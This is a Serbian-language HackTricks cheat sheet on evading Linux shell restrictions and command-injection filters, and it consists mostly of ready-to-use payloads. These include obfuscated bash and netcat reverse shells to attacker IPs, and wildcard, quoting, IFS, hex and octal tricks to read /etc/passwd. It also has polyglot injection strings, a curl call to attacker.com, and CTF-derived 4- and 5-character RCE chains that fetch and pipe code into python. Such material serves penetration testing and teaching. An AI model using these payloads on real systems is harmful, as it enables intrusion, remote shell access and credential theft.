# Zaobilaženje Linux ograničenja

{{#include ../../../banners/hacktricks-training.md}}

## Zaobilaženja uobičajenih ograničenja

Kolekcije za command-injection i WAF-evasion u PayloadsAllTheThings, Bo0oM-ov cheat sheet i dva povezana članka na Secjuice-u pružaju osnovu za varijacije shell sintakse u ovom odeljku.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)</sup>

Za prepoznavanje shell sink-a i potvrdu slepog izvršavanja pogledajte [Command Injection](../../../pentesting-web/command-injection.md).

### Reverse Shell

```bash
# Double-Base64 payload
echo "echo $(echo 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' | base64 | base64)|ba''se''6''4 -''d|ba''se''64 -''d|b''a''s''h" | sed 's/ /${IFS}/g'
# echo${IFS}WW1GemFDQXRhU0ErSmlBdlpHVjJMM1JqY0M4eE1DNHhNQzR4TkM0NEx6UTBORFFnTUQ0bU1Rbz0K|ba''se''6''4${IFS}-''d|ba''se''64${IFS}-''d|b''a''s''h
```

### Kratki Rev shell

```bash
#Trick from Dikline
#Get a rev shell with
(sh)0>/dev/tcp/10.10.10.10/443
#Then get the out of the rev shell executing inside of it:
exec >&0
```

### Bypass putanje i zabranjene reči

```bash
# Question mark binary substitution
/usr/bin/p?ng # /usr/bin/ping
nma? -p 80 localhost # /usr/bin/nmap -p 80 localhost

# Wildcard(*) binary substitution
/usr/bin/who*mi # /usr/bin/whoami

# Wildcard + local directory arguments
touch -- -la # -- stops processing options after the --
ls *
echo * #List current files and folders with echo and wildcard

# [chars]
/usr/bin/n[c] # /usr/bin/nc

# Quotes
'p'i'n'g # ping
"w"h"o"a"m"i # whoami
ech''o test # echo test
ech""o test # echo test
bas''e64 # base64

#Backslashes
\u\n\a\m\e \-\a # uname -a
/\b\i\n/////s\h

# $@
who$@ami #whoami

# Transformations (case, reverse, base64)
$(tr "[A-Z]" "[a-z]"<<<"WhOaMi") #whoami -> Upper case to lower case
$(a="WhOaMi";printf %s "${a,,}") #whoami -> transformation (only bash)
$(rev<<<'imaohw') #whoami
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==) #base64

# Execution through $0
echo whoami|$0

# Uninitialized variables: A uninitialized variable equals to null (nothing)
cat$u /etc$u/passwd$u # Use the uninitialized variable without {} before any symbol
p${u}i${u}n${u}g # Equals to ping, use {} to put the uninitialized variables between valid characters

# New lines
p\
i\
n\
g # These 4 lines will equal to ping

# Fake commands
p$(u)i$(u)n$(u)g # Equals to ping but 3 errors trying to execute "u" are shown
w`u`h`u`o`u`a`u`m`u`i # Equals to whoami but 5 errors trying to execute "u" are shown

# Concatenation of strings using history
!-1 # This will be substitute by the last command executed, and !-2 by the penultimate command
mi # This will throw an error
whoa # This will throw an error
!-1!-2 # This will execute whoami
```

### Zaobilaženje zabranjenih razmaka

```bash
# {form}
{cat,lol.txt} # cat lol.txt
{echo,test} # echo test

# IFS - Internal field separator, change " " for any other character ("]" in this case)
cat${IFS}/etc/passwd # cat /etc/passwd
cat$IFS/etc/passwd # cat /etc/passwd

# Put the command line in a variable and then execute it
IFS=];b=wget]10.10.14.21:53/lol]-P]/tmp;$b
IFS=];b=cat]/etc/passwd;$b # Using 2 ";"
IFS=,;`cat<<<cat,/etc/passwd` # Using cat twice
#  Other way, just change each space for ${IFS}
echo${IFS}test

# Using hex format
X=$'cat\x20/etc/passwd'&&$X

# Using tabs
echo "ls\x09-l" | bash

# Undefined variables and !
$u $u # This will be saved in the history and can be used as a space, please notice that the $u variable is undefined
uname!-1\-a # This equals to uname -a
```

### Zaobilaženje obrnute i obične kose crte

```bash
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

### Zaobilaženje pipe-ova

```bash
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)
```

### Bypass pomoću hex encoding-a

```bash
echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat "$abc"
`echo $'cat\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64'`
cat `xxd -r -p <<< 2f6574632f706173737764`
xxd -r -ps <(echo 2f6574632f706173737764)
cat `xxd -r -ps <(echo 2f6574632f706173737764)`
```

### Nazivi komandi bez slova uz oktalno citiranje

Bash-ovo ANSI-C citiranje `$'...'` dekodira oktalne escape sekvence pri formiranju komandne reči.<sup>[[7]](#references)</sup>

letter-denylist zato može da zakaže ako i dalje dozvoljava `$`, jednostruke navodnike, obrnute kose crte, cifre i separator komandi. Ovo ne zaobilazi ulaz prosleđen kao ispravno citiran argument podataka.<sup>[[13]](#references)</sup>

U ovom lokalnom testu, `:` predstavlja prethodnu komandu, a `\151\144` se dekodira u `id`.<sup>[[7]](#references)</sup> Argumenti mogu biti kodirani kao zasebne reči kada je separator reči dostupan.<sup>[[13]](#references)</sup>

```bash
:;$'\151\144'
```

### Zaobilaženje IP adresa

```bash
# Decimal IPs
127.0.0.1 == 2130706433
```

### Eksfiltracija podataka zasnovana na vremenu

```bash
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
```

### Dobavljanje znakova iz promenljivih okruženja

```bash
echo ${LS_COLORS:10:1} #;
echo ${PATH:0:1} #/
```

### DNS eksfiltracija podataka

Za out-of-band callback-ove, servis poput Burp Collaborator može navesti ciljnu aplikaciju da komunicira sa spoljnim serverom; postojeća veza [**pingb**](http://pingb.in) zadržana je kao istorijska navigacija, a ne kao tvrdnja o trenutnoj dostupnosti.<sup>[[6]](#references)</sup>

### Ugrađene komande

U ograničenoj shell ljusci, dostupne ugrađene komande predstavljaju preostale mogućnosti za ove primere; Bash dokumentuje svoje ugrađene komande i sintaksu izvršavanja.<sup>[[7]](#references)</sup> Ideja potiče od [**devploit**](https://twitter.com/devploit).\
Počnite od postojeće navigacije do [**ugrađenih shell komandi**](https://www.gnu.org/software/bash/manual/html_node/Shell-Builtin-Commands.html), a zatim isprobajte sledeće tehnike specifične za Bash:<sup>[[7]](#references)</sup>

```bash
# Get list of builtins
declare builtins

# In these cases PATH won't be set, so you can try to set it
PATH="/bin" /bin/ls
export PATH="/bin"
declare PATH="/bin"
SHELL=/bin/bash

# Hex
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")
$(echo -e "\x2f\x62\x69\x6e\x2f\x6c\x73")

# Input
read aaa; exec $aaa #Read more commands to execute and execute them
read aaa; eval $aaa

# Get "/" char using printf and env vars
printf %.1s "$PWD"
## Execute /bin/ls
$(printf %.1s "$PWD")bin$(printf %.1s "$PWD")ls
## To get several letters you can use a combination of printf and
declare
declare functions
declare historywords

# Read flag in current dir
source f*
flag.txt:1: command not found: CTF{asdasdasd}

# Read file with read
while read -r line; do echo $line; done < /etc/passwd

# Get env variables
declare

# Get history
history
declare history
declare historywords

# Disable special builtins chars so you can abuse them as scripts
[ #[: ']' expected
## Disable "[" as builtin and enable it as script
enable -n [
echo -e '#!/bin/bash\necho "hello!"' > /tmp/[
chmod +x [
export PATH=/tmp:$PATH
if [ "a" ]; then echo 1; fi # Will print hello!
```

### Polyglot command injection

```bash
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```

### Zaobilaženje potencijalnih regex-ova

```bash
# A regex that only allow letters and numbers might be vulnerable to new line characters
1%0a`curl http://attacker.com`
```

### Bashfuscator

Sledeća naredba koristi Bashfuscator, open-source framework za obfuskaciju Bash-a; link ka repozitorijumu u komentaru koda zadržan je radi navigacije.<sup>[[8]](#references)</sup>

```bash
# From https://github.com/Bashfuscator/Bashfuscator
./bashfuscator -c 'cat /etc/passwd'
```

### RCE sa 5 znakova

Sledeća dva istorijska primera sa 5 znakova zadržana su kao reprodukcije izazova: primarni repozitorijum izazova dostupan je na [repozitorijumu Orange Tsai-ja](https://github.com/orangetw/My-CTF-Web-Challenges), dok je druga write-up veza u bloku koda navigacija čija trenutna dostupnost nije proverena.<sup>[[9]](#references)</sup>

```bash
# From the Orange Tsai BabyFirst Revenge challenge: https://github.com/orangetw/My-CTF-Web-Challenges#babyfirst-revenge
#Orange Tsai solution
## Step 1: generate `ls -t>g` to file "_" to be able to execute ls ordening names by cration date
http://host/?cmd=>ls\
http://host/?cmd=ls>_
http://host/?cmd=>\ \
http://host/?cmd=>-t\
http://host/?cmd=>\>g
http://host/?cmd=ls>>_

## Step2: generate `curl orange.tw|python` to file "g"
## by creating the necesary filenames and writting that content to file "g" executing the previous generated file
http://host/?cmd=>on
http://host/?cmd=>th\
http://host/?cmd=>py\
http://host/?cmd=>\|\
http://host/?cmd=>tw\
http://host/?cmd=>e.\
http://host/?cmd=>ng\
http://host/?cmd=>ra\
http://host/?cmd=>o\
http://host/?cmd=>\ \
http://host/?cmd=>rl\
http://host/?cmd=>cu\
http://host/?cmd=sh _
# Note that a "\" char is added at the end of each filename because "ls" will add a new line between filenames whenwritting to the file

## Finally execute the file "g"
http://host/?cmd=sh g


# Another solution from https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
# Instead of writing scripts to a file, create an alphabetically ordered the command and execute it with "*"
https://infosec.rm-it.de/2017/11/06/hitcon-2017-ctf-babyfirst-revenge/
## Execute tar command over a folder
http://52.199.204.34/?cmd=>tar
http://52.199.204.34/?cmd=>zcf
http://52.199.204.34/?cmd=>zzz
http://52.199.204.34/?cmd=*%20/h*

# Another curiosity if you can read files of the current folder
ln /f*
## If there is a file /flag.txt that will create a hard link
## to it in the current folder
```

### RCE sa 4 karaktera

```bash
# In a similar fashion to the previous bypass this one just need 4 chars to execute commands
# it will follow the same principle of creating the command `ls -t>g` in a file
# and then generate the full command in filenames
# generate "g> ht- sl" to file "v"
'>dir'
'>sl'
'>g\>'
'>ht-'
'*>v'

# reverse file "v" to file "x", content "ls -th >g"
'>rev'
'*v>x'

# generate "curl orange.tw|python;"
'>\;\\'
'>on\\'
'>th\\'
'>py\\'
'>\|\\'
'>tw\\'
'>e.\\'
'>ng\\'
'>ra\\'
'>o\\'
'>\ \\'
'>rl\\'
'>cu\\'

# got shell
'sh x'
'sh g'
```

## Read-Only/Noexec/Distroless Bypass

Ako se nalazite unutar fajl-sistema sa **zaštitama read-only i noexec** ili u **distroless image-u**, okruženje nameće ograničenja izvršavanja dokumentovana u Linux `mount(8)` i projektu Distroless; na povezanoj stranici navedene su tehnike za rad u takvim uslovima.<sup>[[11]](#references)[[12]](#references)</sup>

{{#ref}}
bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

## Chroot & other Jails Bypass

{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

## Space-Based Bash NOP Sled ("Bashsledding")

Kada ranjivost omogućava delimičnu kontrolu argumenta koji na kraju stiže do `system()` ili druge shell funkcije, pozicija payload-a može biti neizvesna. Alan Cao i Will Tan opisuju slučaj sa ograničenim ugrađenim uređajem, u kojem je shell payload upisivan u memorijski mapirani NVRAM, sa razmacima ispred njega.<sup>[[5]](#references)</sup>

Zato možete napraviti *NOP sled za Bash* tako što ćete ispred svoje stvarne komande dodati dugačak niz razmaka ili tabulatora; Bash definiše razmake i tabulatore kao prazne znakove koji razdvajaju reči u jednostavnoj komandi.<sup>[[5]](#references)[[7]](#references)</sup>

```bash
# Payload sprayed into an environment variable / NVRAM entry
"                nc -e /bin/sh 10.0.0.1 4444"
# 16× spaces ───┘ ↑ real command
```

Ako ROP lanac (ili neki drugi primitiv za oštećenje memorije) prosledi pokazivač na string komande koji počinje bilo gde unutar bloka razmaka, Bash može da obradi preostale početne razmake dok ne naiđe na komandu; u navedenom exploit-u za ruter to je omogućilo upotrebu neizvesnih pomeraja stringa.<sup>[[5]](#references)[[7]](#references)</sup>

Praktični slučajevi upotrebe na ograničenim ugrađenim ciljnim sistemima uključuju:<sup>[[5]](#references)</sup>

1. **Blokovi konfiguracije mapirani u memoriju** (npr. NVRAM) kojima mogu da pristupaju različiti procesi.<sup>[[5]](#references)</sup>
2. Kanali za payload u kojima napadač ne može da upiše NULL bajtove radi poravnanja payload-a (opšta prilagodba problema poravnanja).<sup>[[5]](#references)</sup>
3. Ugrađeni uređaji sa skromnim okruženjem BusyBox `ash`/`sh`, koje BusyBox dokumentuje kao applet-e za sisteme sa ograničenim resursima.<sup>[[10]](#references)</sup>

> 🛠️  Kombinujte ovu tehniku sa ROP gadget-ima koji pozivaju `system()` u kontrolisanoj laboratoriji; navedeno istraživanje rutera pokazuje ovu kombinaciju na hardveru sa ograničenim resursima.<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Литература

- [1] [PayloadsAllTheThings - Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#exploits)
- [2] [Bo0oM - WAF-bypass-Cheat-Sheet](https://github.com/Bo0oM/WAF-bypass-Cheat-Sheet)
- [3] [Tehnike zaobilaženja Web Application Firewall-a (WAF) #2 - theMiddle](https://medium.com/secjuice/web-application-firewall-waf-evasion-techniques-2-125995f3e7b0)
- [4] [Tehnike zaobilaženja Web Application Firewall-a (WAF) #3 - theMiddle](https://www.secjuice.com/web-application-firewall-waf-evasion/)
- [5] [Alan Cao i Will Tan — Iskorišćavanje zero-day ranjivosti u napuštenom hardveru – blog Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [6] [Burp Collaborator - PortSwigger](https://portswigger.net/burp/documentation/desktop/tools/collaborator)
- [7] [bash(1) — stranica priručnika za Linux](https://man7.org/linux/man-pages/man1/bash.1.html)
- [8] [Bashfuscator](https://github.com/Bashfuscator/Bashfuscator)
- [9] [My-CTF-Web-Challenges — Orange Tsai](https://github.com/orangetw/My-CTF-Web-Challenges)
- [10] [BusyBox](https://busybox.net/downloads/BusyBox.html)
- [11] [mount(8) — stranica priručnika za Linux](https://man7.org/linux/man-pages/man8/mount.8.html)
- [12] [Distroless](https://github.com/GoogleContainerTools/distroless)
- [13] [Dojo CTF #36: tekstualni prikaz rešenja Shell Escape izazova — YesWeHack](https://www.yeswehack.com/dojo/dojo-ctf-challenge-winners-36)
{{#include ../../../banners/hacktricks-training.md}}
